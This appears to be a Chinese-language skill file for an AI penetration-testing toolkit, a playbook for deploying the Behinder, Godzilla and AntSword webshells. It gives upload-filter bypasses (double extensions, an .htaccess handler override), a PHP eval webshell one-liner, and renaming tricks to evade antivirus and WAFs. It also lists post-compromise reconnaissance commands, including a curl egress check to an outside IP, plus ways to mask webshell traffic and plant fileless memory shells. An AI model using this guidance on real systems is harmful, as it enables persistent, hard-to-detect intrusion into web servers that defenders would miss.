---
name: webshell-toolkit
category: 突破与持久化
requires: []
summary: 冰蝎/哥斯拉/蚁剑 的选型、连接配置、免杀要点与流量特征；含"上线后立刻要做的四件事"
---

# webshell-toolkit —— 冰蝎 / 哥斯拉 / 蚁剑

## 选型（先选再传，能省一轮返工）

| 工具 | 通信 | 特点 | 什么时候选 |
| --- | --- | --- | --- |
| **冰蝎 Behinder** | AES 加密 + 动态密钥 | 流量加密，特征少；类小、体积小 | 目标有流量审计，但容器是 Java/PHP 通用环境 |
| **哥斯拉 Godzilla** | 自定义加密器 + 多载荷 | 支持强加密、可自定义 payload；功能最全 | 需要内存马、需要绕过较强检测；对稳定性要求高 |
| **蚁剑 AntSword** | 明文/弱编码为主 | 插件生态最好、文件管理最顺手 | 内网低对抗环境，追求操作效率 |

**结论**：对外网高对抗目标 → 哥斯拉；通用 Java 站 → 冰蝎；内网顺手干活 → 蚁剑。

## 上传前的准备

1. **确认可写且可执行**：先传一张图片或 txt 验证目录可写；再验证解析（`.php` 是否被当文本返回）
2. **绕扩展名**：`.php.jpg` + 双写、`.phtml/.pht/.php5`、`.htaccess` 覆盖（`AddType application/x-httpd-php .jpg`）
3. **改特征**：类名/变量名随机化、去掉注释头、把 `eval` 换成等价拼接
4. **别用公开默认马**：`<?php @eval($_POST['x']);?>` 这种直接被 WAF 拦

## 连接配置要点

**冰蝎**
- 密码即密钥素材，默认 `rebeyond` 必须改
- 请求体是 AES 加密的二进制，`Content-Type: application/octet-stream`
- 如果返回 200 但内容不对，多半是 PHP 版本/`openssl` 扩展缺失 → 先 `phpinfo()`

**哥斯拉**
- 生成时选「加密器」+「载荷」，**载荷要与目标语言/环境匹配**
- 默认 `pass` 要改；`key` 要改
- 上线后先执行 `whoami; id` 确认执行上下文，再决定要不要提权

**蚁剑**
- 编码器默认即可；有 WAF 时换 Base64 或自定义编码器
- 「虚拟终端」比「命令执行」更好用（保留工作目录和环境变量）

## 上线后立刻做的四件事（顺序别乱）

```bash
# 1) 我在什么权限、什么身份
whoami; id; hostname; pwd

# 2) 我在哪台机器（判断是容器/跳板/生产）
cat /etc/os-release; uname -a; ls -la /; docker ps 2>/dev/null | head

# 3) 能不能出网（决定后续是隧道还是直连）
curl -s -m 5 -o /dev/null -w '%{http_code}' http://203.0.113.10:9000/ || echo "no egress"

# 4) 我要不要提权 / 要不要横向
cat /etc/passwd | tail -5; sudo -n -l 2>/dev/null
```

每一条结果都要落库 —— 这是判断"下一步值不值得投入"的依据：

```powershell
node E:\DSH\tai-kit\bin\tai.mjs shell add --url "http://target/upload/x.jsp" --kind godzilla --asset a_xxx --note "权限 www-data，可出网"
node E:\DSH\tai-kit\bin\tai.mjs evidence add-note "whoami -> www-data; id -> uid=33(www-data); 无 docker" --note "上线基线"
```

## 流量特征与对抗

| 工具 | 典型特征 | 降低特征的做法 |
| --- | --- | --- |
| 冰蝎 | POST + `application/octet-stream` + 定长 AES 块 | 改 Content-Type 为 `application/x-www-form-urlencoded`，payload 塞进参数 |
| 哥斯拉 | 请求头带自定义字段、固定 URI 后缀 | 改 URI、去掉自定义头、改用 GET |
| 蚁剑 | body 里明显 `base64` + `@ini_set` 之类 | 开编码器、切成参数传递 |

## 内存马（哥斯拉/冰蝎都支持）

比文件马抗查杀：不落盘、重启即消失（也可做成 filter 持久）。
代价是需要一次能注册 Filter/Listener 的机会，且**调试困难**。
上内存马之前先把「怎么确认自己还活着」想清楚：固定 URI + 固定响应特征。

## 收尾

- 项目结束删文件马；内存马要靠重启容器或反注册
- 记录你上传过的**每个路径**（台账 `webshell` 表就是干这个的），否则清理必然遗漏
- 别把 webshell 密码写进报告 —— `tai report` 默认脱敏，别用 `--secrets` 出正式报告
